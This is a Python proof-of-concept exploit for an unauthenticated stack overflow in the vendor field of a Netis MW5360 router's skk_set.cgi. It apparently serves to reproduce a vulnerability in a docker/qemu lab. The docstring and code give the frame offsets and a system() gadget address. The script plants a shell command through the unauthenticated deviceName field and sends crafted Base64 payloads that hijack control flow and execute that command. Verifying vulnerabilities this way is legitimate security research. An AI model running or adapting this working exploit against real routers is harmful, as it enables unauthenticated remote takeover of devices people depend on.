#!/usr/bin/env python3
"""VULN-mw5360-74-rce-br-host-vendor — Netis Systems MW5360 V1.0.1.7563
unauthenticated skk_set.cgi br_host_vendor_set/vendor Base64decode stack
buffer overflow (CWE-121) -> controlled $ra/$fp -> system() command execution
(CWE-94).

Strengthens VULN-mw5360-47 (crash-only DoS entry of the same decode overflow)
to a working control-flow-hijack RCE.

Path (netis.cgi.mips, MIPS32-LE, base 0x400000):

  POST /cgi-bin/skk_set.cgi
    -> skk_set 0x419790 -> loop_set 0x4193b4 -> CGI_SET_FUNC_MAP entry 66
       (br_host_vendor_set, 0x43b7c8) -> set_br_host_vendor 0x418f94
       frame 0x78: sw ra,0x74(sp); sw fp,0x70(sp); move fp,sp
       get_form_value(params,"mac")   0x418fb8 -> find_nHost (0x429e70)
       get_form_value(params,"vendor") 0x418fd0
       Base64decode($fp+0x2c, vendor)  0x419040..0x41904c   (no length arg)
       snprintf(rec+0x34, 0x20, "%s", $fp+0x2c) 0x419074
       epilogue 0x4190b0: move sp,fp; lw ra,0x74(sp); lw fp,0x70(sp);
       addiu sp,sp,0x78; jr ra (0x4190c0)

  Frame geometry relative to B = $fp+0x2c:
    B+0x000 .. B+0x043  the 0x44-byte region below saved $fp
    B+0x044             saved $fp ($fp+0x70)
    B+0x048             saved $ra ($fp+0x74)
  A decoded vendor of exactly 0x4b (75) bytes puts Base64decode's trailing
  NUL at B+0x4b = the top byte of the saved $ra word, so the 3 low bytes of
  saved $ra control the whole word 0x0041xxxx.

  Gadget used (inside netis.cgi .text):
    0x410238 addiu $t8,$fp,0xa0
    0x41023c move  $a0,$t8
    0x410240 jal   0x429ca0    ; system@plt
  Saved $fp = DEST - 0xa0 makes $a0 = DEST.  DEST is the shared-MIB slot
  pMib+0x1b = the deviceName string (oid 0x158, pMib+0x1b), written by the
  same unauthenticated skk_set.cgi (`time_set=1&deviceName=<cmd>`).

Precondition (same as VULN-mw5360-47): find_nHost(mac, host_list) must find
the MAC, i.e. the br_host host list (SysV shm, count at +0xb0, records at
+0xb4 stride 0x60, MAC at record+4) must contain one entry.  On a real device
the list is filled by the br_host kernel module; in this qemu lab there is no
such module (host list is empty), so the PoC seeds one host record
(MAC 02:11:22:33:44:55) into the shm through `docker exec` + /proc/<boa>/mem
(lab-only seeding, same as VULN-mw5360-47).

Checks in this PoC (all must hold for PASS):
  1. baseline: GET /login.html -> 200;
  2. unauthenticated context: skk_get routerState login_flag=0 (no Cookie);
  3. lab: container publishing the port is found; marker absent before;
  4. precondition: unseeded host list -> br_host_vendor_set POST returns ["1"];
  5. lab seeding: one host record written; skk_get app=arpList lists the MAC;
  6. control: vendor=base64("ok") -> ["SUCCESS"]; marker absent;
  7. setup: unauth skk_set.cgi time_set=1&deviceName=<cmd> -> ["SUCCESS"];
  8. calibration: same-shape payload (saved $ra = 0x416534 jr-ra self loop,
     saved $fp = 0x11111111) spins the skk_set.cgi process; reading its
     /proc/<pid>/mem locates the decode buffer B, and the /proc/<pid>/maps
     SysV shared-MIB mapping holds <cmd> at offset 0x1b (pMib+0x1b);
  9. exploit: same-length payload with saved $fp = DEST-0xa0 and
     saved $ra = 0x410238 runs system(cmd) -> marker file == REPRO_NONCE;
 10. after exploit: the exploited CGI is gone; boa still serves /login.html 200.

Usage:
    python3 poc/vuln-mw5360-74-rce-br-host-vendor.py --target http://127.0.0.1:56700
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-74-rce-br-host-vendor.py --target 127.0.0.1 --port 56700
"""
import argparse
import base64
import http.client
import os
import re
import subprocess
import sys
import threading
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
ARPLIST_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=arpList"
MAC = "02:11:22:33:44:55"
MAC_BYTES_ESCAPED = r"\002\021\042\063\104\125"   # 02 11 22 33 44 55
PWN_FILE = "/tmp/v74_pwn"

PLEN = 0x4B         # 75 decoded bytes: trailing NUL lands at B+0x4b (saved $ra top byte)
FP_SLOT = 0x44      # B+0x44 = saved $fp ($fp+0x70)
RA_SLOT = 0x48      # B+0x48 = saved $ra ($fp+0x74); bytes 0x48..0x4a + NUL
GADGET = 0x410238   # addiu $t8,$fp,0xa0; move $a0,$t8; jal system@plt (0x429ca0)
LOOP = 0x416534     # `jr $ra` self-loop at the loop_setTbl epilogue
MARK = b"A" * 0x44
# signature at B+0x44: saved $fp (0x11111111) | saved $ra (0x416534, top byte NUL)
SIG = b"\x11\x11\x11\x11" + b"\x34\x65\x41\x00"
STACK_SPAN = 0x800000   # 8 MiB guest stack mapping under qemu-mipsel-static


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=20):
    """Return (status, body_text); never raises; no proxy; adds X-Repro-Nonce."""
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: docker container that publishes `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if (":%d->" % port) in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=40)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def dexe_bytes(container, args):
    try:
        r = subprocess.run(["docker", "exec", container] + args, capture_output=True, timeout=40)
        return r.returncode, r.stdout or b""
    except Exception:
        return 1, b""


def find_spinning_cgi(container):
    """PIDs of /qemu-mipsel-static ./skk_set.cgi processes (ours only)."""
    rc, out = dexe(container,
                   'for p in /proc/[0-9]*; do c=$(cat $p/cmdline 2>/dev/null | '
                   'tr "\\0" " "); case "$c" in *skk_set.cgi*) echo "$p $c";; esac; done')
    pids = []
    for line in out.splitlines():
        parts = line.split()
        if len(parts) > 1 and parts[0].startswith("/proc/") and \
                parts[1] == "/qemu-mipsel-static" and "skk_set.cgi" in line:
            pids.append(parts[0].split("/")[-1])
    return pids


def read_guest_stack(container, pid):
    """Read the 8 MiB guest stack mapping of `pid`; return (base, bytes)."""
    rc, maps = dexe(container, "cat /proc/%s/maps" % pid)
    base = None
    for line in maps.splitlines():
        parts = line.split()
        if len(parts) == 5 and parts[1].startswith("rw") and "-" in parts[0]:
            a, b = parts[0].split("-")
            try:
                if int(b, 16) - int(a, 16) == STACK_SPAN:
                    base = int(a, 16)
                    break
            except ValueError:
                pass
    if base is None:
        return None, b""
    rc, out = dexe_bytes(container,
                         ["/hostbin/busybox", "dd", "if=/proc/%s/mem" % pid,
                          "bs=4096", "skip=%d" % (base // 4096),
                          "count=%d" % (STACK_SPAN // 4096)])
    return base, out


def read_guest_mem(container, pid, addr, size):
    """Read `size` bytes at guest address `addr` from /proc/pid/mem."""
    base = addr & ~0xFFF
    count = (addr - base + size + 0xFFF) // 0x1000 + 1
    rc, out = dexe_bytes(container,
                         ["/hostbin/busybox", "dd", "if=/proc/%s/mem" % pid,
                          "bs=4096", "skip=%d" % (base // 4096),
                          "count=%d" % count])
    return out[addr - base:addr - base + size]


def shm_mappings(container, pid):
    """(start, end, line) for every SysV shared-memory mapping of pid."""
    rc, maps = dexe(container, "cat /proc/%s/maps" % pid)
    out = []
    for line in maps.splitlines():
        if "SYSV" in line:
            rng = line.split()[0]
            a, b = rng.split("-")
            out.append((int(a, 16), int(b, 16), line))
    return out


def boa_shm(container):
    """Lab helper: locate the boa qemu process and its 0x4000 br_host shm."""
    script = r'''
for p in /proc/[0-9]*; do
  [ "$p" = "/proc/$$" ] && continue
  c=$(tr "\0" " " < $p/cmdline 2>/dev/null)
  case "$c" in "/qemu-mipsel-static /bin/boa"*) pid=${p#/proc/}; break;; esac
done
[ -n "$pid" ] || { echo "NOPID"; exit 3; }
echo "PID $pid"
grep SYSV /proc/$pid/maps
'''
    rc, out = dexe(container, script)
    m = re.search(r"^PID (\d+)$", out, re.M)
    if not m:
        return None, None, "boa pid not found"
    pid = int(m.group(1))
    for ln in out.splitlines():
        mm = re.match(r"^([0-9a-f]+)-([0-9a-f]+)\s+\S+\s+\S+\s+\S+\s+\d+\s+\S*SYSV", ln)
        if not mm:
            continue
        start, end = int(mm.group(1), 16), int(mm.group(2), 16)
        if end - start == 0x4000:
            return pid, start, ln.strip()
    return None, None, "no 0x4000 SysV shm mapping in boa"


def seed_host(container, pid, base):
    """Lab helper: write one host record (MAC 02:11:22:33:44:55) into the
    br_host shared-memory list (count +0xb0, records +0xb4 stride 0x60,
    MAC at record+4)."""
    script = (
        "printf '\\001\\000\\000\\000' | dd of=/proc/%d/mem bs=1 seek=%d conv=notrunc 2>/dev/null; "
        "printf '%s' | dd of=/proc/%d/mem bs=1 seek=%d conv=notrunc 2>/dev/null; "
        "dd if=/proc/%d/mem bs=1 skip=%d count=16 2>/dev/null | od -An -tx1 -v"
    ) % (pid, base + 0xB0, MAC_BYTES_ESCAPED, pid, base + 0xB8, pid, base + 0xB0)
    rc, out = dexe(container, script)
    want = "01 00 00 00 00 00 00 00 02 11 22 33 44 55"
    flat = " ".join(out.split())
    return (want in flat), flat[:200]


def _b64_safe_quote(s, safe="", encoding=None, errors=None):
    """Leave base64 chars (+ / =) literal so the body length is content-independent."""
    return urllib.parse.quote(s, safe="+/=", encoding=encoding or "utf-8",
                              errors=errors or "strict")


def br_host_body(vendor_b64):
    d = {"mode_name": "skk_set", "br_host_vendor_set": "1", "mac": MAC,
         "vendor": vendor_b64}
    return urllib.parse.urlencode(d, quote_via=_b64_safe_quote).encode()


def post_form(url, params, timeout=20):
    data = urllib.parse.urlencode(params, quote_via=_b64_safe_quote).encode()
    return http_request(url, method="POST", data=data,
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        timeout=timeout)


def build_cal_payload():
    """Calibration: saved $fp = 0x11111111, saved $ra = jr $ra (self loop)."""
    b = bytearray(b"A" * PLEN)
    b[FP_SLOT:FP_SLOT + 4] = (0x11111111).to_bytes(4, "little")
    b[RA_SLOT:RA_SLOT + 3] = LOOP.to_bytes(4, "little")[:3]
    return bytes(b)


def build_exploit_payload(dest):
    """Exploit: saved $fp = dest-0xa0 (gadget a0 = dest), saved $ra = GADGET."""
    b = bytearray(b"A" * PLEN)
    b[FP_SLOT:FP_SLOT + 4] = (dest - 0xA0).to_bytes(4, "little")
    b[RA_SLOT:RA_SLOT + 3] = GADGET.to_bytes(4, "little")[:3]
    return bytes(b)


def send_raw(host, port, body, nonce_val):
    """Fire the skk_set POST over http.client (blocking; call in a thread)."""
    def go():
        try:
            c = http.client.HTTPConnection(host, port, timeout=60)
            c.request("POST", SKKSET, body=body,
                      headers={"Content-Type": "application/x-www-form-urlencoded",
                               "X-Repro-Nonce": nonce_val})
            r = c.getresponse()
            print("[info] %s response: HTTP %s body=%r" % (
                SKKSET, r.status, r.read()[:120]))
        except Exception as e:
            print("[info] request ended: %s" % e)
    t = threading.Thread(target=go, daemon=True)
    t.start()
    return t


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    nonce_val = nonce()
    print("target=%s port=%d nonce=%s" % (host, port, nonce_val or "<none>"))

    checks = Checks()
    try:
        # 1 — baseline
        st, body = http_request(base + "/login.html")
        checks.add("baseline: GET /login.html -> 200", st == 200, "HTTP %s" % st)

        st, body = http_request(base + STATE_QUERY)
        m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
        lf = m.group(1) if m else "?"
        checks.add("unauthenticated context: skk_get routerState login_flag=0 "
                   "(no Cookie sent)", st == 200 and lf == "0",
                   "HTTP %s login_flag=%s" % (st, lf))

        # 2 — lab container + clean marker
        cont, msg = find_container(port)
        checks.add("lab: container publishing the port is found", cont is not None,
                   "%s (%s)" % (cont, msg))
        if cont is None:
            finish("UNVERIFIED", "cannot find the lab container for port %d -- this PoC "
                   "needs the docker exec observation channel to read the guest stack" % port)
        rc, out = dexe(cont, "test -e %s && echo EXIST || echo ABSENT" % PWN_FILE)
        checks.add("baseline: marker file %s absent before the trigger" % PWN_FILE,
                   "EXIST" not in out, "probe=%r" % out[-80:])

        # 3 — precondition: unseeded host list -> find_nHost fails, returns ["1"]
        short_b64 = base64.b64encode(b"ok").decode()
        st, body = http_request(
            base + SKKSET, method="POST", data=br_host_body(short_b64),
            headers={"Content-Type": "application/x-www-form-urlencoded"})
        checks.add("precondition: unseeded host list -> br_host_vendor_set POST returns "
                   '["1"] (find_nHost failed), no SUCCESS',
                   st == 200 and body.strip() == '["1"]' and '"SUCCESS"' not in body,
                   "HTTP %s body=%r" % (st, body[:60]))

        # 4 — lab seeding (br_host host list is filled by a kernel module on
        #     real hardware; this qemu lab has no such module)
        bpid, bbase, info = boa_shm(cont)
        checks.add("lab seeding: boa qemu process and its 0x4000 SysV shm found",
                   bpid is not None, "boa_pid=%s shm=0x%x" % (bpid, bbase or 0))
        if bpid is None:
            finish("UNVERIFIED", "lab seeding failed: %s" % info)
        ok, readback = seed_host(cont, bpid, bbase)
        checks.add("lab seeding: one host record (MAC %s) written into the br_host shm list" % MAC,
                   ok, "shm@0x%x readback=%s" % (bbase, readback))
        st, body = http_request(base + ARPLIST_QUERY)
        needle = '"arp_mac":"%s"' % MAC
        checks.add("seeding: skk_get app=arpList lists the seeded MAC", st == 200 and needle in body,
                   "HTTP %s arp_mac_present=%s" % (st, needle in body))

        # 5 — control: benign vendor
        st, body = http_request(
            base + SKKSET, method="POST", data=br_host_body(short_b64),
            headers={"Content-Type": "application/x-www-form-urlencoded"})
        checks.add('control: vendor=base64("ok") -> 200 ["SUCCESS"]',
                   st == 200 and '"SUCCESS"' in body, "HTTP %s body=%r" % (st, body[:80]))
        rc, out = dexe(cont, "test -e %s && echo EXIST || echo ABSENT" % PWN_FILE)
        checks.add("control: benign vendor leaves the marker file absent",
                   "EXIST" not in out, "probe=%r" % out[-80:])

        # 6 — command lives in shared MIB: deviceName (pMib+0x1b, oid 0x158)
        cmd = ":;echo %s>%s;kill -9 $PPID #" % (nonce_val, PWN_FILE)
        if len(cmd) > 64:
            finish("FAIL", "command length %d exceeds deviceName 64-char limit" % len(cmd))
        st, body = post_form(base + SKKSET,
                             {"mode_name": "skk_set", "time_set": "1", "deviceName": cmd})
        checks.add("setup: unauth skk_set.cgi time_set=1&deviceName=<cmd> -> [\"SUCCESS\"]",
                   st == 200 and '"SUCCESS"' in body, "HTTP %s body=%r" % (st, body[:80]))

        # 7 — calibration request (same body length as exploit)
        cal_b64 = base64.b64encode(build_cal_payload()).decode()
        exp_probe_b64 = base64.b64encode(build_exploit_payload(0x2B48001B)).decode()
        if len(br_host_body(cal_b64)) != len(br_host_body(exp_probe_b64)):
            finish("FAIL", "calibration body length != exploit body length")
        print("[info] body length=%d (calibration == exploit)" % len(br_host_body(cal_b64)))
        dexe(cont, "rm -f /tmp/lock_all.lock; true")
        send_raw(host, port, br_host_body(cal_b64), nonce_val)

        B = None
        hung_pid = None
        dest = None
        deadline = time.time() + 15.0
        while time.time() < deadline and B is None:
            for pid in find_spinning_cgi(cont):
                sbase, dump = read_guest_stack(cont, pid)
                if not dump:
                    continue
                idxs = []
                k = 0
                while True:
                    k = dump.find(SIG, k)
                    if k < 0:
                        break
                    idxs.append(k)
                    k += 1
                if not idxs:
                    continue
                i = max(idxs)
                cand = i - FP_SLOT
                if dump[cand:cand + 0x44] != MARK:
                    continue
                B = sbase + cand
                hung_pid = pid
                break
            if B is None:
                time.sleep(0.15)
        checks.add("calibration: spinning skk_set.cgi stack contains the signature; "
                   "B measured", B is not None,
                   ("B=0x%x pid=%s" % (B, hung_pid)) if B is not None else
                   "no signature in stack")

        # 8 — calibration of the shared-MIB slot that holds <cmd>
        if B is not None and hung_pid is not None:
            for a, b, line in shm_mappings(cont, hung_pid):
                if b - a <= 0x1000:
                    continue
                shm = read_guest_mem(cont, hung_pid, a, b - a)
                off = shm.find(cmd.encode())
                if off >= 0 and off == 0x1B:
                    dest = a + off
                    break
            checks.add("calibration: shared-MIB mapping holds deviceName <cmd> at offset 0x1b",
                       dest is not None,
                       ("pMib=0x%x DEST=0x%x" % (dest - 0x1B, dest)) if dest is not None else
                       "cmd not found at offset 0x1b of any SysV mapping")
        if hung_pid is not None:
            dexe(cont, "kill -9 %s 2>/dev/null; true" % hung_pid)
        if B is None:
            finish("FAIL", "calibration failed: no spinning skk_set.cgi stack with the signature")
        if dest is None:
            finish("FAIL", "calibration failed: deviceName command not found at pMib+0x1b")

        # lab-only cleanup: the killed calibration CGI leaves /tmp/lock_all.lock
        dexe(cont, "rm -f /tmp/lock_all.lock; true")

        # 9 — exploit request
        exp_b64 = base64.b64encode(build_exploit_payload(dest)).decode()
        body_exp = br_host_body(exp_b64)
        print("[info] exploit body length=%d dest=0x%x saved_fp=0x%x" % (
            len(body_exp), dest, dest - 0xA0))
        send_raw(host, port, body_exp, nonce_val)

        got = ""
        deadline = time.time() + 25.0
        while time.time() < deadline:
            rc, out = dexe(cont, "cat %s 2>/dev/null; echo RC=$?" % PWN_FILE)
            if "RC=0" in out:
                got = out.split("RC=")[0].strip()
                break
            time.sleep(0.15)
        checks.add("exploit: controlled $ra -> gadget jal system -> marker file written",
                   got == nonce_val, "marker=%r expected=%r" % (got[:80], nonce_val))

        # 10 — CGI ended; boa still serving
        left = find_spinning_cgi(cont)
        t0 = time.time()
        while left and time.time() - t0 < 8.0:
            time.sleep(0.2)
            left = find_spinning_cgi(cont)
        checks.add("exploit: exploited skk_set.cgi process is gone (killed via $PPID)",
                   len(left) == 0, "remaining=%r" % (left,))
        st, _ = http_request(base + "/login.html")
        checks.add("after exploit: boa still serving /login.html -> 200", st == 200,
                   "HTTP %s" % st)

        if not checks.all_ok:
            bad = [i["name"] for i in checks.items if not i["ok"]]
            finish("FAIL", "failed checks: %s" % "; ".join(bad)[:300])

        finish("PASS",
               "unauthenticated POST skk_set.cgi br_host_vendor_set=1&mac=%s "
               "vendor=base64(75B) overflowed set_br_host_vendor()'s stack slot at "
               "$fp+0x2c; saved $ra/$fp overwritten ($ra=0x410238 gadget: addiu "
               "t8,fp,0xa0; move a0,t8; jal system@0x429ca0), saved $fp=0x%x -> "
               "a0=0x%x = pMib+0x1b holding the deviceName string set by unauth "
               "skk_set time_set=1; %s == REPRO_NONCE (B=0x%x, NUL at B+0x4b "
               "completes saved $ra; host list seeded in lab)" % (
                   MAC, dest - 0xA0, dest, PWN_FILE, B))
    except SystemExit:
        raise
    except Exception:
        traceback.print_exc()
        finish("FAIL", "exception: %s" % traceback.format_exc(limit=1).replace("\n", " ")[:200])


if __name__ == "__main__":
    main()
